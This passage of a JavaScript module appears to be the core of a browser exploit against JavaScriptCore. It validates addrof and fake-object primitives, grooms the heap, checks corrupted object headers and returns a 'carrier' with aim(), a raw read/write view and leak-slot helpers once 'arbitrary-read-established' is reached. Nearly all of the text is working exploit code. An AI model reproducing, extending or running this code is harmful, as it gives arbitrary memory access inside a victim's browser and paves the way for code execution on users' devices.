  const fakeChars = copiedLength >= 8 ? copiedLength - 8 : 0;
  const sourceCovered = fakeChars * 2 <= CARRIER_BYTES;

  if (tally.charsMin === 0 || copiedLength < tally.charsMin)
    tally.charsMin = copiedLength;
  if (copiedLength > tally.charsMax) tally.charsMax = copiedLength;

  const requiredSourceBytes = fakeChars * 2;
  const minimumSlots =
    Math.ceil(requiredSourceBytes / 8);

  emit(
    "ADDROF-COVERAGE",
    `chars=${copiedLength}` +
    `-need=${requiredSourceBytes}` +
    `-have=${CARRIER_BYTES}` +
    `-minSlots=${minimumSlots}`
  );

  emit("ADDROF-RETURNED", REVISION);
  emit("ADDROF-COPY", `chars=${copiedLength}-source-covered=${sourceCovered}`);
  emit(
    "ADDROF-POINTERS",
    `HOST=${hex(a0)}-TARGET=${hex(b0)}` +
      `-HOST2=${hex(a1)}-TARGET2=${hex(b1)}`,
  );

  if (!(repeated && distinct && plausible)) {
    finishEarlySafeAttempt(
      "ADDROF-FAIL",
      `repeat=${repeated}-distinct=${distinct}` +
        `-plausible=${plausible}-covered=${sourceCovered}-minSlots=${minimumSlots}`,
      "addrof-validation",
    );
    return;
  }

  capturedString = null;
  capturedWords = null;
  preparedSymbolObject = null;
  leakedScope = null;
  getterCarrier = null;

  try {
    if (typeof globalThis.gc === "function") {
      globalThis.gc();
    }
  } catch (e) {}

  hostAddress = a0;
  targetAddress = b0;
  targetAddressHigh = Math.floor(targetAddress / 0x100000000);
  targetAddressLow = targetAddress - targetAddressHigh * 0x100000000;
  if (
    targetAddressHigh < 0 ||
    targetAddressHigh > 0xffff ||
    targetAddressLow < 0 ||
    targetAddressLow > 0xffffffff ||
    Math.floor(targetAddressLow) !== targetAddressLow ||
    targetAddressLow + targetAddressHigh * 0x100000000 !== targetAddress
  ) {
    finishEarlySafeAttempt(
      "TARGET-ADDRESS-FAIL",
      `target=${hex(targetAddress)}`,
      "target-address",
    );
    return;
  }

  fakeAddress = hostAddress + 0x10;
  if (!plausibleCell(fakeAddress) || fakeAddress - hostAddress !== 0x10) {
    finishEarlySafeAttempt(
      "FAKE-ADDRESS-FAIL",
      `host=${hex(hostAddress)}`,
      "fake-address",
    );
    return;
  }
  emit(
    "FAKE-ADDRESS",
    `host=${hex(hostAddress)}-fake=${hex(fakeAddress)}` + "-delta=0x10",
  );
  // run55: the graph was stored before addrof, so it cannot contain the fake
  // address. The last-double experiment therefore stores it a second time,
  // now that the address is known, just before the groom.
  if (lastSlotMode === "dbl" || lastSlotMode === "dblenc" || lastSlotMode === "tail") {
    storeLastDouble(fakeAddress);
  }
  runGroomAndLoad();
}

function reportComposition() {
  if (compositionState < 0) {
    tally.threw++;
    emit(
      retrySafe ? "SSV-PLACEMENT-MISS" : "LOAD-THREW",
      `${compositionError?.name}:` +
        String(compositionError?.message).slice(0, 80),
    );
    if (!retrySafe) failed();
    else scheduleSafeRetry("placement-throw");
    return;
  }

  if (compositionState === 2) {
    tally.clean++;
    emit("NORMAL-CLONE-MISS", "known-reference-returned=true");
    if (compositionLength !== EXPECTED_LENGTH) probeSerializationOnce();
    scheduleSafeRetry("normal-clone-miss");
    return;
  }

  if (compositionState === 3) {
    if (candidateEverReturned) tally.confused++;
    emit(
      identityResult === -1
        ? "CARRIER-IDENTITY-FAIL"
        : zeroHeaderMiss
          ? "ZERO-HEADER-MISS"
          : retrySafe
            ? "COMPOSITION-LENGTH-MISS"
            : "VALIDATION-MISMATCH",
      `rw=${rwHeaderOK}-holder=${holderHeaderOK}` +
        `-function=${functionHeaderOK}` +
        `-native-executable=${nativeExecutableHeaderOK}` +
        `-repeat=${pointersRepeated}-retry-safe=${retrySafe}` +
        `-identity=${identityResult}` +
        `-len=${compositionLength}`,
    );
    if (compositionLength !== EXPECTED_LENGTH && !serializeProbed) {
      probeSerializationOnce();
    }
    if (!retrySafe) failed();
    else
      scheduleSafeRetry(
        zeroHeaderMiss ? "zero-header-miss" : "composition-length-mismatch",
      );
    return;
  }

  if (compositionState === 0) {
    emit("NO-RESULT", "critical-load-did-not-finish");
    failed();
    return;
  }

  emit(
    "SSV-RETURNED-CLEARED",
    `length=${compositionLength}` + "-predecessor-cleared=true",
  );
  emit(
    "RW-CARRIER",
    `sid=${hex(profile.carrierSID)}` +
      `-vector=${hex(rwOriginalVector)}` +
      `-length=${hex(uint32At(rwHeader, 0x18))}` +
      `-mode=${hex(profile.carrierMode)}`,
  );
  emit(
    "HOLDER",
    `cell=${hex(targetAddress)}` +
      `-textarea=${hex(anchorElementAddress)}` +
      `-markerA=${hex(markerAAddress)}-markerB=${hex(markerBAddress)}`,
  );
  emit(
    "JSC-PROFILE",
    `u8=${hex(profile.carrierType)}` +
      `-u8flags=${hex(profile.carrierFlags)}` +
      `-mode=${hex(profile.carrierMode)}` +
      `-obj=${hex(profile.holderType)}` +
      `-objflags=${hex(profile.holderFlags)}` +
      `-fn=${hex(profile.functionType)}` +
      `-fnflags=${hex(profile.functionFlags)}` +
      `-nx=${hex(profile.nativeExecType)}` +
      `-nxflags=${hex(profile.nativeExecFlags)}`,
  );
  emit("RW-HEADER-HEX", dumpHex(rwHeader, CELL_BYTES));

  const leakPass =
    rwHeaderOK &&
    holderHeaderOK &&
    functionHeaderOK &&
    nativeExecutableHeaderOK &&
    pointersRepeated &&
    restoreObserved &&
    liveCandidate !== null;

  if (!leakPass) {
    emit(
      "READ-PRIMITIVE-MISMATCH",
      `rw=${rwHeaderOK}` +
        `-holder=${holderHeaderOK}-function=${functionHeaderOK}` +
        `-native=${nativeExecutableHeaderOK}` +
        `-repeat=${pointersRepeated}-restore=${restoreObserved}`,
    );

    liveCandidate = null;
    failed();
    return;
  }

  emit(
    "READ-PRIMITIVE-PASS",
    "arbitrary-read-established" + "-firmware-offsets-asserted=none",
  );

  try {
    history.replaceState(null, "");
  } catch {}

  stopped = true;
  running = false;
  const resolve = settleResolve;
  settleResolve = null;
  settleReject = null;
  if (resolve !== null) resolve(buildCarrier());
}

function buildCarrier() {
  profile.cellSize = 0x20;

  return {
    aim(address) {
      if (liveCandidate === null)
        throw new Error("core.aim: carrier is no longer live");
      if (!plausibleAddress(address))
        throw new RangeError(`core.aim: implausible address ${address}`);
      aimCarrier(liveCandidate, address);
    },
    restore() {
      if (liveCandidate === null)
        throw new Error("core.restore: carrier is no longer live");
      restoreCarrier(liveCandidate);
    },

    get view() {
      return rwView;
    },
    windowBytes: RW_BUFFER_SIZE,

    holder: targetHolder,
    holderAddress: targetAddress,
    leakSlotOffset: LEAK_SLOT_OFFSET,
    leakSlotAddress: targetAddress + LEAK_SLOT_OFFSET,
    setLeakSlot(value) {
      targetHolder.q2 = value;
    },
    clearLeakSlot() {
      targetHolder.q2 = markerObjectA;
    },

    anchorObject: markerObjectA,
    anchorObjectAddress: markerAAddress,
    textarea: anchorElement,
    textareaAddress: anchorElementAddress,

    profile,
    attempts: attemptNumber,
    validate: plausibleAddress,

    hostAddress,
    fakeAddress,

    assertHome() {
      if (
        liveCandidate === null ||
        rwView === null ||
        targetView === null ||
        rwMirror === null
      )
        return false;
      return (
        rwView[0] === 0x3c && rwMirror[0] === 0x3c && targetView[0] === 0xa5
      );
    },
  };
}

export function establishPrimitive(options) {
  const opts = options || {};

  if (fakeReleased)
    return Promise.reject(
      new Error(
        "core: the fake cell has been released to the real-cell pair -- " +
          "establishPrimitive cannot run again in this page",
      ),
    );
  if (running) return Promise.reject(new Error("core: already running"));
  if (
    typeof BigInt !== "function" ||
    typeof MessageChannel !== "function" ||
    typeof Symbol !== "function" ||
    typeof history === "undefined" ||
    typeof history.replaceState !== "function"
  )
    return Promise.reject(new Error("core: unsupported browser"));

  onEvent = typeof opts.onEvent === "function" ? opts.onEvent : null;
  criticalBarrier =
    typeof opts.beforeCriticalLoad === "function"
      ? opts.beforeCriticalLoad
      : defaultCriticalBarrier;

  if (criticalBarrier === defaultCriticalBarrier) ensureBarrierNode();
  attemptCeiling =
    typeof opts.maxAttempts === "number" && opts.maxAttempts > 0
      ? opts.maxAttempts
      : 0;

  running = true;
  stopped = false;
  attemptNumber = 1;
  initSweep();
  try {
    sessionStorage.removeItem(attemptKey);
  } catch {}

  return new Promise((resolve, reject) => {
    settleResolve = resolve;
    settleReject = reject;
    startAttempt();
  });
}

const RELEASED_BINDINGS = [
  "liveCandidate",
  "fakeHost",
  "lengthWord",
  "getterCarrier",
  "leakedScope",
  "preparedSymbolObject",
  "capturedString",
  "capturedWords",
  "predecessorWords",
  "outerGraph",
  "fillerGraph",
  "referenceTarget",
  "keepAlive",
];

export function releaseFakeCell() {
  const report = {
    released: RELEASED_BINDINGS.slice(),
    alreadyReleased: fakeReleased,
    hostAddress,
    fakeAddress,
    historyCleared: false,
  };
  if (fakeReleased) return report;

  liveCandidate = null;
  fakeHost = null;
  lengthWord = null;

  getterCarrier = null;
  leakedScope = null;
  preparedSymbolObject = null;

  capturedString = null;
  capturedWords = null;

  predecessorWords = null;
  outerGraph = null;
  fillerGraph = null;
  referenceTarget = null;
  keepAlive = null;

  try {
    history.replaceState(null, "");
    report.historyCleared = history.state === null;
  } catch (_) {}

  fakeReleased = true;
  stopped = true;
  running = false;

  retryScheduled = false;
  return report;
}

export function fakeCellReleased() {
  return fakeReleased;
}

export function carrierHeaderCopy() {
  return rwHeader.slice(0, CELL_BYTES);
}

export function carrierHomeVector() {
  return rwOriginalVector;
}

